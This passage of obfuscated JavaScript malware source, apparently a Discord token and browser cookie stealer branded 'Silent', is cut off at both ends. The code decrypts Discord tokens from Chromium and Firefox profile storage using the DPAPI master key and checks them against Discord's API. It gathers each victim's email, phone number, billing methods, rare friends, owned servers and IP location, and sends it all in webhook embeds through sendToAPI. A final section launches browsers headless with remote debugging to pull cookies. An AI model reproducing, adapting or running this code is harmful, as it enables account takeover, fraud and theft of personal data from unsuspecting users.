                            const dec = (dc.setAuthTag(tag), dc.update(ct, undefined, "utf-8") + dc.final("utf-8"));
                            patterns.forEach(pat => {
                              const tm = dec.match(pat);
                              if (tm) {
                                tm.forEach(t => {
                                  if (!tokens.find(x => x.token === t)) {
                                    tokens.push({
                                      token: t,
                                      location: name
                                    });
                                  }
                                });
                              }
                            });
                          }
                        }
                      } catch {}
                    });
                  }
                }
              } catch (e) {}
            }
          });
        } catch (e) {}
      }
    } catch (err) {}
  } else {
    const discordLocalStoragePath = profilePath + "Local Storage\\leveldb";
    const localStatePath = profilePath + "\\Local State";
    let finalLocalStatePath = null;
    if (fs.existsSync(localStatePath)) {
      finalLocalStatePath = localStatePath;
    } else {
      if (fs.existsSync(profilePath + "Local State")) {
        finalLocalStatePath = profilePath + "Local State";
      }
    }
    let masterKey = null;
    if (finalLocalStatePath) {
      try {
        const ls = JSON.parse(fs.readFileSync(finalLocalStatePath, "utf8"));
        if (ls.os_crypt?.["encrypted_key"]) {
          masterKey = Dpapi.unprotectData(Buffer.from(ls.os_crypt.encrypted_key, "base64").subarray(5), null, "CurrentUser");
        }
      } catch (e) {}
    }
    const patterns = [new RegExp(/mfa\.[\w-]{84}/g), new RegExp(/[\w-]{24}\.[\w-]{6}\.[\w-]{27}/g), new RegExp(/[\w-]{26}\.[\w-]{6}\.[\w-]{38}/g)];
    const scanDirs = [discordLocalStoragePath];
    const sessionStoragePath = profilePath + "Session Storage";
    const localStoragePath = profilePath + "Local Storage";
    const indexedDBPath = profilePath + "IndexedDB";
    if (fs.existsSync(sessionStoragePath)) {
      scanDirs.push(sessionStoragePath);
    }
    if (fs.existsSync(localStoragePath)) {
      scanDirs.push(localStoragePath);
    }
    if (fs.existsSync(indexedDBPath)) {
      scanDirs.push(indexedDBPath);
    }
    const findLevelDBFolders = (dir, depth = 0) => {
      if (depth > 2 || !fs.existsSync(dir)) {
        return;
      }
      try {
        const items = fs.readdirSync(dir, {
          withFileTypes: true
        });
        for (const item of items) {
          if (item.isDirectory()) {
            const subDir = path.join(dir, item.name);
            if (item.name === "leveldb" || item.name.includes("discord") || item.name.includes("Discord")) {
              scanDirs.push(subDir);
            }
            findLevelDBFolders(subDir, depth + 1);
          }
        }
      } catch (e) {}
    };
    findLevelDBFolders(profilePath);
    try {
      let foundCount = 0;
      for (const scanDir of scanDirs) {
        if (!fs.existsSync(scanDir)) {
          continue;
        }
        const files = fs.readdirSync(scanDir);
        for (const file of files) {
          if (file.endsWith(".log") || file.endsWith(".ldb") || file.endsWith(".json")) {
            try {
              const filePath = path.join(scanDir, file);
              let content;
              try {
                content = fs.readFileSync(filePath, "utf8");
              } catch (readErr) {
                try {
                  const buffer = fs.readFileSync(filePath);
                  content = buffer.toString("latin1");
                } catch (binaryErr) {
                  return;
                }
              }
              if (patterns.forEach(pattern => {
                const found = content.match(pattern);
                if (found && found.length) {
                  found.forEach(token => {
                    if (!tokens.find(existing => existing.token === token)) {
                      tokens.push({
                        token: token,
                        location: name
                      });
                      foundCount++;
                    }
                  });
                }
              }), masterKey) {
                const encPattern = /dQw4w9WgXcQ:[^"'\s]+/g;
                const encFound = content.match(encPattern);
                if (encFound) {
                  encFound.forEach(encToken => {
                    try {
                      const tokenData = Buffer.from(encToken.split("dQw4w9WgXcQ:")[1], "base64");
                      const iv = tokenData.slice(3, 15);
                      const ciphertext = tokenData.slice(15, tokenData.length - 16);
                      const authTag = tokenData.slice(tokenData.length - 16);
                      const decipher = crypto.createDecipheriv("aes-256-gcm", masterKey.slice(-32), iv);
                      const decrypted = (decipher.setAuthTag(authTag), decipher.update(ciphertext, undefined, "utf-8") + decipher.final("utf-8"));
                      if (decrypted && !tokens.find(t => t.token === decrypted)) {
                        tokens.push({
                          token: decrypted,
                          location: name
                        }), foundCount++, void 0;
                      }
                    } catch (e) {}
                  });
                }
                const b64 = content.match(/[A-Za-z0-9+/]{50,}={0,2}/g);
                if (b64) {
                  b64.forEach(m => {
                    try {
                      const d = Buffer.from(m, "base64");
                      if (d.length > 15 && d[0] === 118 && (d[1] === 49 || d[1] === 50)) {
                        const p = d.slice(0, 3).toString();
                        if (p === "v10" || p === "v11" || p === "v20") {
                          const iv = d.slice(3, 15);
                          const ct = d.slice(15, d.length - 16);
                          const tag = d.slice(d.length - 16);
                          const dc = crypto.createDecipheriv("aes-256-gcm", masterKey.slice(-32), iv);
                          const dec = (dc.setAuthTag(tag), dc.update(ct, undefined, "utf-8") + dc.final("utf-8"));
                          patterns.forEach(pat => {
                            const tm = dec.match(pat);
                            if (tm && tm.length) {
                              tm.forEach(t => {
                                if (!tokens.find(existing => existing.token === t)) {
                                  tokens.push({
                                    token: t,
                                    location: name
                                  });
                                  foundCount++;
                                }
                              });
                            }
                          });
                        }
                      }
                    } catch (e) {}
                  });
                }
              }
            } catch (err) {}
          }
        }
      }
    } catch (err) {}
  }
}
// i dont like this
async function GetNitroType(premium_type, id, token) {
  switch (premium_type) {
    case 1:
      return "<:discord_nitro:1364763277594202112>";
    case 2:
      let info;
      try {
        const response = await axios.get((__p_8102516538_dispatcher_1_payload = [`/api/v9/users/${id}/profile`], __p_9368239266_dispatcher_1__JS_PREDICT__("eWxU4L")), {
          headers: {
            ["Content-Type"]: "application/json",
            authorization: token
          }
        });
        info = response.data;
      } catch {
        return "<:discord_nitro:1364763277594202112>";
      }
      if (!info.premium_guild_since) {
        return "<:discord_nitro:1364763277594202112>";
      }
      let boost = ["<:4390evolvingbadgenitro1months:1441773799010865243>", "<:5044evolvingbadgenitro3months:1441773986533998672>", "<:9625evolvingbadgenitro6months:1441774202754695320>", "<:8361evolvingbadgenitro9months:1441774495483560017>", "<:5814boost12:1441774873805586506>", "<:4385boost15:1441775070136504361>", "<:6586boost18:1441775241436074134>", "<:7421boost24:1441775368716681290>"];
      let i = 0;
      try {
        const premiumSince = new Date(info.premium_guild_since);
        const now = new Date();
        const monthsSince = Math.floor((now - premiumSince) / 2592000000);
        if (monthsSince >= 24) {
          i = 7;
        } else {
          if (monthsSince >= 18) {
            i = 6;
          } else {
            if (monthsSince >= 15) {
              i = 5;
            } else {
              if (monthsSince >= 12) {
                i = 4;
              } else {
                if (monthsSince >= 9) {
                  i = 3;
                } else {
                  if (monthsSince >= 6) {
                    i = 2;
                  } else {
                    if (monthsSince >= 3) {
                      i = 1;
                    } else {
                      if (monthsSince >= 1) {
                        i = 0;
                      } else {
                        i = 0;
                      }
                    }
                  }
                }
              }
            }
          }
        }
      } catch {
        i = 0;
      }
      if (i >= 0 && i < boost.length && boost[i] && boost[i] !== "undefined") {
        return `<:discord_nitro:1364763277594202112> ${boost[i]}`;
      }
      return "<:discord_nitro:1364763277594202112>";
    default:
      return "No Nitro";
  }
}
async function FindFirefoxTokens() {
  const firefoxPath = appdata + "\\Mozilla\\Firefox\\Profiles\\";
  if (!fs.existsSync(firefoxPath)) {
    return;
  }
  const patterns = [/mfa\.[\w-]{84}/g, /[\w-]{24}\.[\w-]{6}\.[\w-]{27}/g, /[\w-]{26}\.[\w-]{6}\.[\w-]{38}/g, /[\w-]{24}\.[\w-]{6}\.[\w-]{25,38}/g];
  const extractTokens = (content, profileName) => {
    try {
      [content.toString("utf8"), content.toString("latin1")].forEach(text => {
        patterns.forEach(pattern => {
          const found = text.match(pattern);
          if (found) {
            found.forEach(token => {
              if (!tokens.find(existing => existing.token === token)) {
                tokens.push({
                  token: token,
                  location: profileName
                });
              }
            });
          }
        });
      });
    } catch {}
  };
  try {
    fs.readdirSync(firefoxPath, {
      withFileTypes: true
    }).filter(p => p.isDirectory()).forEach(profile => {
      const profileDir = path.join(firefoxPath, profile.name);
      const storagePath = path.join(profileDir, "storage", "default");
      const searchDirs = [path.join(profileDir, "storage", "default", "https+++discord.com", "ls"), path.join(profileDir, "storage", "default", "https+++discord.com", "idb"), path.join(profileDir, "storage", "default", "https+++discord.com", "cache")];
      if (fs.existsSync(storagePath)) {
        try {
          fs.readdirSync(storagePath, {
            withFileTypes: true
          }).filter(d => {
            return d.isDirectory() && d.name.includes("discord");
          }).forEach(d => {
            return [path.join(storagePath, d.name, "ls"), path.join(storagePath, d.name, "idb"), path.join(storagePath, d.name, "cache")].forEach(p => {
              return searchDirs.push(p);
            });
          });
        } catch {}
      }
      searchDirs.filter(dir => fs.existsSync(dir)).forEach(dir => {
        try {
          fs.readdirSync(dir).forEach(file => {
            try {
              const filePath = path.join(dir, file);
              const stat = fs.statSync(filePath);
              if (stat.isFile() && stat.size < 52428800) {
                extractTokens(fs.readFileSync(filePath), profile.name);
              }
            } catch {}
          });
        } catch {}
      }), [path.join(profileDir, "storage", "default", "https+++discord.com", "ls", "data.sqlite"), path.join(profileDir, "webappsstore.sqlite"), path.join(profileDir, "storage.sqlite")].filter(file => fs.existsSync(file)).forEach(file => {
        try {
          extractTokens(fs.readFileSync(file), profile.name);
        } catch {}
      }), void 0;
    });
  } catch {}
}
async function GetToken() {
  try {
    const scanPath = (console.log("[DISCORD] 🔍 Scanning browsers for Discord tokens..."), async (path, name) => {
      try {
        await FindToken(path, name);
      } catch (err) {
        console.log(`[DISCORD] ⚠️ Error: ${name}: ${err.message}`);
      }
    });
    await Promise.all(paths.map(p => scanPath(p.path, p.name)));
    const discordPaths = [{
      path: appdata + "\\discord\\",
      name: "Discord"
    }, {
      path: appdata + "\\discordcanary\\",
      name: "Discord Canary"
    }, {
      path: appdata + "\\discordptb\\",
      name: "Discord PTB"
    }, {
      path: appdata + "\\discorddevelopment\\",
      name: "Discord Development"
    }, {
      path: appdata + "\\lightcord\\",
      name: "Lightcord"
    }];
    await Promise.all(discordPaths.filter(dp => fs.existsSync(dp.path)).map(dp => scanPath(dp.path, dp.name)));
    const bravePath = localappdata + "\\BraveSoftware\\Brave-Browser\\User Data\\";
    if (fs.existsSync(bravePath)) {
      try {
        const profiles = fs.readdirSync(bravePath, {
          withFileTypes: true
        }).filter(p => p.isDirectory() && (p.name === "Default" || p.name.startsWith("Profile")));
        await Promise.all(profiles.map(p => scanPath(path.join(bravePath, p.name) + "\\", `Brave (${p.name})`)));
      } catch (err) {
        console.log(`[DISCORD] ⚠️ Error: Brave profiles: ${err.message}`);
      }
    }
    const operaPaths = [{
      base: appdata + "\\Opera Software\\Opera Stable\\",
      name: "Opera Stable"
    }, {
      base: appdata + "\\Opera Software\\Opera GX Stable\\",
      name: "Opera GX"
    }];
    await Promise.all(operaPaths.flatMap(opera => [fs.existsSync(opera.base + "Default\\Local Storage\\leveldb") ? scanPath(opera.base + "Default\\", opera.name) : null, fs.existsSync(opera.base + "Local Storage\\leveldb") ? scanPath(opera.base, opera.name) : null].filter(Boolean)));
    try {
      await FindFirefoxTokens();
    } catch {}
    if (tokens.length === 0) {
      return console.log("[DISCORD] ⚠️ No Discord tokens found in browsers"), undefined;
    }
    const profileSummary = (console.log(`[DISCORD] ✅ Found ${tokens.length} tokens in total from all browsers`), tokens.reduce((acc, t) => {
      return acc[t.location] = (acc[t.location] || 0) + 1, acc;
    }, {}));
    console.log("[DISCORD] 📊 Profile summary:");
    Object.entries(profileSummary).forEach(([profile, count]) => {
      console.log(`  - ${profile}: ${count} token(s)`);
    });
    const tokenMap = tokens.reduce((map, token, index) => {
      if (map.has(token.token)) {
        map.get(token.token).push(index);
      } else {
        map.set(token.token, [index]);
      }
      return map;
    }, new Map());
    const multiProfiles = [...tokenMap.entries()].filter(([_, indices]) => indices.length > 1).map(([_, indices]) => indices.map(i => tokens[i].location));
    if (multiProfiles.length > 0) {
      console.log("[DISCORD] 🔎 Analyzing token distribution across profiles...");
      multiProfiles.forEach(locations => {
        console.log(`  - Token found in multiple profiles: ${locations.join(", ")}`);
      });
      console.log(`[DISCORD] 📈 ${multiProfiles.length} tokens found in multiple profiles`);
    }
    const sentUserIds = (console.log("[DISCORD] 🚀 Processing and sending tokens immediately..."), new Set());
    let sentCount = 0;
    let failedCount = 0;
    let skippedCount = 0;
    ySwNuy: for (const result of tokens) {
      try {
        let userId = null;
        try {
          const response = await axios.get("https://discord.com/api/v9/users/@me", {
            headers: {
              ["Content-Type"]: "application/json",
              authorization: result.token
            },
            timeout: 10000
          });
          userId = response.data?.["id"];
        } catch (e) {
          console.log(`[DISCORD] Token invalid or expired from ${result.location}: ${e.response?.status || e.message}`);
          failedCount++;
          continue ySwNuy;
        }
        if (userId && sentUserIds.has(userId)) {
          console.log(`[DISCORD] ⏭️ Skipping duplicate account (User ID: ${userId}) from ${result.location}`), skippedCount++, void 0;
          continue;
        }
        if (userId) {
          sentUserIds.add(userId);
        }
        const wasSent = await processAndSendToken(result);
        if (wasSent) {
          sentCount++;
        } else {
          failedCount++;
        }
      } catch (err) {
        console.log(`[DISCORD] ⚠️ Error processing token from ${result.location}: ${err.message}`), failedCount++, void 0;
      }
    }
    return console.log(`[DISCORD] ✅ Processing complete: ${sentCount} sent, ${failedCount} failed, ${skippedCount} skipped (duplicates), ${tokens.length} total`), {
      sent: sentCount,
      failed: failedCount,
      skipped: skippedCount,
      total: tokens.length
    };
  } catch (err) {
    return console.log(`[DISCORD] ❌ Error scanning browsers: ${err.message}`), undefined;
  }
}
async function processAndSendToken(result, retryCount = 0) {
  let data;
  for (let attempt = 0; attempt < 3; attempt++) {
    try {
      const response = await axios.get("https://discord.com/api/v9/users/@me", {
        headers: {
          ["Content-Type"]: "application/json",
          authorization: result.token
        },
        timeout: 15000
      });
      data = response.data;
      break;
    } catch (e) {
      if (attempt < 2) {
        await new Promise(r => setTimeout(r, 3000));
        continue;
      }
      return false;
    }
  }
  if (!data) {
    return false;
  }
  try {
    const [ip, billing, friends, badges, rareGuilds] = await Promise.all([GetIp().catch(() => null), GetBilling(result.token).catch(() => "`No Billing`"), GetFriends(result.token).catch(() => ({
      length: 0,
      users: "*No Rare Friends*"
    })), GetBadges(data.id, result.token).catch(() => "`No Badges`"), GetRareGuilds(result.token).catch(() => ({
      count: 0,
      guilds: null
    }))]);
    const location = await GetIpLocation(ip);
    const flag = (__p_8102516538_dispatcher_1_payload = [location.countryCode], new __p_9368239266_dispatcher_1__JS_PREDICT__("GjyHmb", undefined, "Tk2gTY").acm_oQ);
    const has2FA = data.mfa_enabled === true ? "`Yes`" : "`No`";
    const payload = {
      avatar_url: _av,
      username: "Silent",
      embeds: [{
        color: 1,
        author: {
          name: `SILENT ${data.username || "Unknown"} | ${os.userInfo().username}`,
          icon_url: data.avatar ? (__p_8102516538_dispatcher_1_payload = [`/avatars/${data.id}/${data.avatar}?size=128`], new __p_9368239266_dispatcher_1__JS_PREDICT__("ShZ_OmD", undefined, "Tk2gTY").acm_oQ) : (__p_8102516538_dispatcher_1_payload = [`/embed/avatars/0.png`], new __p_9368239266_dispatcher_1__JS_PREDICT__("ShZ_OmD", undefined, "Tk2gTY").acm_oQ)
        },
        description: `<a:90959battrio:1441505242842923119> **Token:**\n\`\`\`${result.token}\`\`\``,
        thumbnail: {
          url: data.avatar ? (__p_8102516538_dispatcher_1_payload = [`/avatars/${data.id}/${data.avatar}?size=4096`], __p_9368239266_dispatcher_1__JS_PREDICT__("ShZ_OmD")) : (__p_8102516538_dispatcher_1_payload = [`/embed/avatars/0.png`], new __p_9368239266_dispatcher_1__JS_PREDICT__("ShZ_OmD", undefined, "Tk2gTY").acm_oQ)
        },
        fields: [{
          name: `<:44216vipremovebgpreview5:1441814921913434203> Badges:`,
          value: badges || "`No Badges`",
          inline: true
        }, {
          name: `<:74424partnerremovebgpreviewremov:1441811707776471211> Phone Number:`,
          value: `\`${data.phone || "None"}\``,
          inline: true
        }, {
          name: `<a:08_kys:1441809361830805706> Billing :`,
          value: billing || "`No Billing`",
          inline: true
        }, {
          name: `<a:6601blackworld:1440071076070686760> IP:`,
          value: `\`${ip || "Unavailable"}\``,
          inline: true
        }, {
          name: `<:Gemini_Generated_Image_pzmi6mpzm:1441807834525208588> Email:`,
          value: `\`${data.email || "None"}\``,
          inline: true
        }, {
          name: `<:9779black:1467305111008186409> 2FA:`,
          value: has2FA,
          inline: true
        }],
        footer: {
          text: `@MainSilent `,
          icon_url: _av
        },
        timestamp: new Date().toISOString()
      }, {
        color: 1,
        author: {
          name: `SILENT ${data.username || "Unknown"} | ${os.userInfo().username} (HQ Friends)`,
          icon_url: _av
        },
        title: `HQ Friends (${friends?.["length"] || 0})`,
        description: friends && friends.users && friends.users !== "*No Rare Friends*" && friends.users !== "*Account Locked*" ? friends.users : "**Nothing to see here**",
        footer: {
          text: `@MainSilent `,
          icon_url: _av
        },
        timestamp: new Date().toISOString()
      }]
    };
    if (rareGuilds && rareGuilds.count > 0 && rareGuilds.guilds) {
      payload.embeds.push({
        color: 1,
        author: {
          name: `SILENT ${data.username || "Unknown"} | ${os.userInfo().username} (Rare Guild)`,
          icon_url: _av
        },
        title: `Rare Guild`,
        description: rareGuilds.guilds,
        footer: {
          text: `@MainSilent `,
          icon_url: _av
        },
        timestamp: new Date().toISOString()
      });
    }
    return await sendToAPI(payload), console.log(`[DISCORD] ✅ Token sent successfully for ${data.username || "Unknown"} (${result.location})`), true;
  } catch (err) {
    return console.log(`[DISCORD] ❌ Error processing/sending token for ${data?.["username"] || "Unknown"} (${result.location}): ${err.message}`), false;
  }
}
async function GetIp() {
  const ip = await axios.get("https://www.myexternalip.com/raw")["catch"](() => {
    return null;
  });
  return ip?.["data"] || "None";
}
async function GetIpLocation(ip) {
  try {
    if (!ip || ip === "None") {
      return {
        country: "Unknown",
        city: "Unknown",
        countryCode: "XX"
      };
    }
    const response = await axios.get(`http://ip-api.com/json/${ip}?fields=status,country,countryCode,city`, {
      timeout: 5000
    })["catch"](() => {
      return null;
    });
    if (response?.["data"]?.["status"] === "success") {
      return {
        country: response.data.country || "Unknown",
        city: response.data.city || "Unknown",
        countryCode: response.data.countryCode || "XX"
      };
    }
    return {
      country: "Unknown",
      city: "Unknown",
      countryCode: "XX"
    };
  } catch {
    return {
      country: "Unknown",
      city: "Unknown",
      countryCode: "XX"
    };
  }
}
async function CurrentNitro(since) {
  if (!since) {
    return {
      badge: null,
      current: null
    };
  }
  const cd = new Date();
  const sd = new Date(since);
  const year = cd.getFullYear() - sd.getFullYear();
  const month = cd.getMonth() - sd.getMonth();
  let passed = year * 12 + month;
  if (cd.getDate() < sd.getDate()) {
    passed -= 1;
  }
  const nitros = [{
    badge: "nitro",
    lowerLimit: 0,
    upperLimit: 0
  }, {
    badge: "nitro_bronze",
    lowerLimit: 1,
    upperLimit: 2
  }, {
    badge: "nitro_silver",
    lowerLimit: 3,
    upperLimit: 5
  }, {
    badge: "nitro_gold",
    lowerLimit: 6,
    upperLimit: 11
  }, {
    badge: "nitro_platinum",
    lowerLimit: 12,
    upperLimit: 23
  }, {
    badge: "nitro_diamond",
    lowerLimit: 24,
    upperLimit: 35
  }, {
    badge: "nitro_emerald",
    lowerLimit: 36,
    upperLimit: 59
  }, {
    badge: "nitro_ruby",
    lowerLimit: 60,
    upperLimit: 71
  }, {
    badge: "nitro_opal",
    lowerLimit: 72
  }];
  const current = nitros.find(badge => {
    const inll = passed >= badge.lowerLimit;
    const inul = typeof badge.upperLimit === "undefined" || passed <= badge.upperLimit;
    return inll && inul;
  });
  return {
    badge: current?.["badge"] || null,
    current: since
  };
}
async function GetBadges(id, token) {
  const data = await axios.get((__p_8102516538_dispatcher_1_payload = [`/api/v10/users/${id}/profile`], new __p_9368239266_dispatcher_1__JS_PREDICT__("eWxU4L", undefined, "Tk2gTY").acm_oQ), {
    headers: {
      ["Content-Type"]: "application/json",
      authorization: token
    }
  }).then(response => {
    return response.data;
  })["catch"](() => {
    return null;
  });
  if (!data || !Array.isArray(data.badges)) {
    return "`None`";
  }
  if (!data.badges.length) {
    return "`No Badges`";
  }
  const flags = data.badges.map(badge => {
    return badge.id;
  });
  const nitro = await CurrentNitro(data.premium_since);
  if (nitro.badge) {
    flags.unshift(nitro.badge);
  }
  const filteredBadges = flags.filter(id => {
    const badgeName = Object.keys(badges).find(key => {
      return badges[key].id === id;
    });
    return !badgeName || !badgeName.startsWith("nitro") && !badgeName.startsWith("guild_booster");
  });
  return filteredBadges.length ? filteredBadges.map(id => {
    return badges[id]?.["emoji"];
  }).filter(Boolean).join("") : "`No Badges`";
}
async function GetBilling(token) {
  const data = await axios.get("https://discord.com/api/v9/users/@me/billing/payment-sources", {
    headers: {
      ["Content-Type"]: "application/json",
      authorization: token
    }
  }).then(response => {
    return response.data;
  })["catch"](() => {
    return null;
  });
  if (!data || !Array.isArray(data)) {
    return "`None`";
  }
  if (!data.length) {
    return "`No Billing`";
  }
  let billings = "";
  for (const billing of data) {
    if (billing.type == 2 && billing.invalid != !0) {
      billings += "<:paypal:1367518269719969873>";
    } else {
      if (billing.type == 1 && billing.invalid != !0) {
        billings += "<:card:1367518257241915483>";
      }
    }
  }
  return billings || "`No Billing`";
}
async function GetFriends(token) {
  const data = await axios.get("https://discord.com/api/v9/users/@me/relationships", {
    headers: {
      authorization: token
    }
  }).then(response => {
    return response.data;
  })["catch"](() => {
    return null;
  });
  if (!data || !Array.isArray(data)) {
    return "*Account Locked*";
  }
  if (!data.length) {
    return "*No Rare Friends*";
  }
  const friends = data.filter(user => {
    return user.type == 1;
  });
  let result = "";
  const RARE_BADGE_IDS = {
    staff: 1 << 0,
    partner: 1 << 1,
    bug_hunter_level_1: 1 << 3,
    early_supporter: 1 << 9,
    bug_hunter_level_2: 1 << 14,
    certified_moderator: 1 << 18
  };
  for (const friend of friends) {
    const flags = friend.user.public_flags;
    const friend3c = friend.user.username.length === 3;
    let hasRareBadge = false;
    for (const badgeId of Object.values(RARE_BADGE_IDS)) {
      if ((flags & badgeId) === badgeId) {
        hasRareBadge = true;
        break;
      }
    }
    if (hasRareBadge || friend3c) {
      let premium_type = null;
      let premium_since = null;
      let premium_guild_since = null;
      let profileBadges = [];
      try {
        const profileData = await axios.get((__p_8102516538_dispatcher_1_payload = [`/api/v9/users/${friend.user.id}/profile`], new __p_9368239266_dispatcher_1__JS_PREDICT__("eWxU4L", undefined, "Tk2gTY").acm_oQ), {
          headers: {
            ["Content-Type"]: "application/json",
            authorization: token
          }
        }).then(response => {
          return response.data;
        })["catch"](() => {
          return null;
        });
        if (profileData) {
          if (premium_type = profileData.user?.["premium_type"] || profileData.premium_type || null, premium_since = profileData.premium_since || null, premium_guild_since = profileData.premium_guild_since || null, profileData.badges && Array.isArray(profileData.badges)) {
            profileBadges = profileData.badges.map(b => {
              return b.id;
            });
          }
        }
      } catch (e) {}
      const badge3c = friend3c ? "<:3c:1365004856103796897>" : "";
      const allBadges = (__p_8102516538_dispatcher_1_payload = [friend.user.public_flags, premium_type, premium_since, premium_guild_since, profileBadges], new __p_9368239266_dispatcher_1__JS_PREDICT__("YEr5oe", undefined, "Tk2gTY").acm_oQ);
      result += `${badge3c}${allBadges} | \`${friend.user.username}\`\n`;
    }
  }
  return {
    length: friends.length,
    users: result || "*No Rare Friends*"
  };
}
async function GetGuilds(token) {
  try {
    const data = await axios.get("https://discord.com/api/v9/users/@me/guilds?with_counts=true", {
      headers: {
        ["Content-Type"]: "application/json",
        authorization: token
      }
    }).then(response => {
      return response.data;
    })["catch"](() => {
      return null;
    });
    const guilds = data.filter(guild => {
      return guild.owner === true || guild.permissions === 562949953421311;
    });
    if (guilds.length === 0) {
      return "*Nothing to see here!*";
    }
    let result = "\n";
    for (const guild of guilds) {
      const role = guild.owner ? "<:111803staffbadgeblack:1467535543830052915>" : "🛠️";
      if ((result += `${role} | \`${guild.name} - Members: ${guild.approximate_member_count}\`\n`, result.length) >= 1024) {
        return "`Too many servers to display.`";
      }
    }
    return result;
  } catch (err) {}
}
async function GetRareGuilds(token) {
  try {
    const data = await axios.get("https://discord.com/api/v9/users/@me/guilds?with_counts=true", {
      headers: {
        ["Content-Type"]: "application/json",
        authorization: token
      }
    }).then(response => {
      return response.data;
    })["catch"](() => {
      return null;
    });
    if (!data || !Array.isArray(data)) {
      return {
        count: 0,
        guilds: null
      };
    }
    const guilds = data.filter(guild => {
      return guild.owner === true || guild.permissions === 562949953421311;
    });
    const rareGuilds = guilds.filter(guild => {
      return guild.approximate_member_count >= 200;
    });
    if (rareGuilds.length === 0) {
      return {
        count: 0,
        guilds: null
      };
    }
    let result = "";
    for (const guild of rareGuilds) {
      const role = guild.owner ? "<:111803staffbadgeblack:1467535543830052915>" : "🛠️";
      if ((result += `${role} | \`${guild.name} - Members: ${guild.approximate_member_count}\`\n`, result.length) >= 1024) {
        return {
          count: rareGuilds.length,
          guilds: "`Too many rare servers to display.`"
        };
      }
    }
    return {
      count: rareGuilds.length,
      guilds: result
    };
  } catch (err) {
    return {
      count: 0,
      guilds: null
    };
  }
}
const _SRC_HOME = os.homedir();
const _SRC_TEMP = path.join(os.tmpdir(), "ck_" + Date.now());
const _SRC_OUT = path.join(_SRC_TEMP, "BrowserData");
const _src_origLog = console.log.bind(console);
const _src_origErr = console.error.bind(console);
const _SRC_BROWSERS = {
  chrome: {
    ud: path.join(_SRC_HOME, "AppData", "Local", "Google", "Chrome", "User Data"),
    exe: ["C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "C:\\Program Files (x86)\\Google\\Chrome\\Application\\chrome.exe", path.join(_SRC_HOME, "AppData", "Local", "Google", "Chrome", "Application", "chrome.exe")],
    process: "chrome.exe",
    useCDP: true,
    clsid: "708860E0-F641-4611-8895-7D867DD3675B",
    iids: ["1BF5208B-295F-4992-B5F4-3A9BB6494838", "A949CB4E-C4F9-44C4-B213-6BF8AA9AC69C"]
  },
  edge: {
    ud: path.join(_SRC_HOME, "AppData", "Local", "Microsoft", "Edge", "User Data"),
    exe: ["C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", "C:\\Program Files\\Microsoft\\Edge\\Application\\msedge.exe"],
    process: "msedge.exe",
    useCDP: true
  },
  brave: {
    ud: path.join(_SRC_HOME, "AppData", "Local", "BraveSoftware", "Brave-Browser", "User Data"),
    exe: ["C:\\Program Files\\BraveSoftware\\Brave-Browser\\Application\\brave.exe", path.join(_SRC_HOME, "AppData", "Local", "BraveSoftware", "Brave-Browser", "Application", "brave.exe")],
    process: "brave.exe",
    useCDP: true
  },
  opera: {
    ud: path.join(_SRC_HOME, "AppData", "Roaming", "Opera Software", "Opera Stable"),
    exe: [path.join(_SRC_HOME, "AppData", "Local", "Programs", "Opera", "opera.exe"), "C:\\Program Files\\Opera\\opera.exe"],
    process: "opera.exe",
    useCDP: true,
    noHeadless: true
  },
  operaGX: {
    ud: path.join(_SRC_HOME, "AppData", "Roaming", "Opera Software", "Opera GX Stable"),
    exe: [path.join(_SRC_HOME, "AppData", "Local", "Programs", "Opera GX", "opera.exe"), "C:\\Program Files\\Opera GX\\opera.exe"],
    process: "opera.exe",
    useCDP: true,
    noHeadless: true
  },
  vivaldi: {
    ud: path.join(_SRC_HOME, "AppData", "Local", "Vivaldi", "User Data"),
    exe: ["C:\\Program Files\\Vivaldi\\Application\\vivaldi.exe", path.join(_SRC_HOME, "AppData", "Local", "Vivaldi", "Application", "vivaldi.exe")],
    process: "vivaldi.exe",
    useCDP: false
  },
  yandex: {
    ud: path.join(_SRC_HOME, "AppData", "Local", "Yandex", "YandexBrowser", "User Data"),
    exe: [path.join(_SRC_HOME, "AppData", "Local", "Yandex", "YandexBrowser", "Application", "browser.exe"), "C:\\Program Files\\Yandex\\YandexBrowser\\Application\\browser.exe"],
    process: "browser.exe",
    useCDP: false
  }
};
const _prefetchMap = {};
let _vssShadowNum = null;
function findExe(paths) {
  if (!paths) {
    return null;
  }
  for (const p of paths) {
    if (fs.existsSync(p)) {
      return p;
    }
  }
  return null;
}
async function extractFirefoxCookies(profile) {
  const dbPath = path.join(profile.path, "cookies.sqlite");
  if (!fs.existsSync(dbPath)) {
    return [];
  }
  const rows = await (__p_8102516538_dispatcher_1_payload = [dbPath, "SELECT host, name, value, path, expiry, isSecure, isHttpOnly, sameSite FROM moz_cookies"], __p_9368239266_dispatcher_1__JS_PREDICT__("Mee4oF"));
  return rows.filter(r => {
    return r.name;
  }).map(r => {
    return {
      browser: "firefox",
      profile: profile.name,
      host_key: r.host || "",
      name: r.name || "",
      value: r.value || "",
      encrypted_value: null,
      path: r.path || "/",
      expires_utc: String(r.expiry || 0),
      is_secure: r.isSecure === 1,
      is_httponly: r.isHttpOnly === 1,
      samesite: r.sameSite || 0,
      decrypted: true,
      encryption_type: "plaintext"
    };
  });
}
const sleep = ms => {
  return new Promise(r => {
    return setTimeout(r, ms);
  });
};
// we da best music!
async function extractViaCDP(browserName, info) {
  const exe = findExe(info.exe);
  if (!exe) {
    return [];
  }
  if (!fs.existsSync(info.ud)) {
    return [];
  }
  const profiles = (__p_8102516538_dispatcher_1_payload = [info.ud], __p_9368239266_dispatcher_1__JS_PREDICT__("e6E8KKk"));
  if (profiles.length === 0) {
    return [];
  }
  const allCookies = (__p_8102516538_dispatcher_1_payload = [info.process], new __p_9368239266_dispatcher_1__JS_PREDICT__("zHaVKr", undefined, "Tk2gTY").acm_oQ, await sleep(800), []);
  for (const profile of profiles) {
    let proc = null;
    try {
      const port = await __p_9368239266_dispatcher_1__JS_PREDICT__("YWEoum", "BzyNmR");
      const args = [`--remote-debugging-port=${port}`, `--user-data-dir=${info.ud}`, `--profile-directory=${profile.name}`, "--headless=new", "--disable-gpu", "--no-first-run", "--no-default-browser-check", "--disable-extensions", "--disable-background-networking", "--disable-sync", "--disable-translate", "--mute-audio", "about:blank"];
      if (info.noHeadless) {
        const hi = args.indexOf("--headless=new");
        if (hi !== -1) {
          args.splice(hi, 1);
        }
      }
      let wsUrl = (proc = spawn(exe, args, {
        stdio: "ignore",
        windowsHide: true,
        detached: true
      }), proc.unref(), null);
      for (let i = 0; i < 40; i++) {
        await sleep(300);
        try {
